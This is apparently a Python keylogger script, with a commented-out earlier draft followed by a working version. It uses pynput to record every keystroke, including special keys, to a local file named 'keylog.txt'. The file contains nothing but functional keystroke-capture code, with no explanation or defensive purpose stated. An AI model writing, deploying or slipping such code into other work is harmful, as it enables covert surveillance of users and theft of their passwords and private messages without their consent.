# from pynput import keyboard

# log_file = "keylog.txt"

# def on_press(key):
#     try:
#         # Log alphanumeric keys and symbols
#         with open(log_file, 'a') as f:
#             f.write(f'{key.char}')
#     except AttributeError:
#         # Handle special keys
#         with open(log_file, 'a') as f:
#             f.write(f'[{key}]')

# with keyboard.Listener(on_press=on_press) as listener:
#     listener.join()
from pynput import keyboard

log_file = "keylog.txt"

def on_press(key):
    try:
        # Handle Enter key specially
        if key == keyboard.Key.enter:
            with open(log_file, 'a') as f:
                f.write('\n')  # New line for Enter
            return  # Don't write anything else
        # Log alphanumeric keys and symbols
        with open(log_file, 'a') as f:
            f.write(f'{key.char}')
    except AttributeError:
        # Handle special keys
        with open(log_file, 'a') as f:
            f.write(f'[{key}]')

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()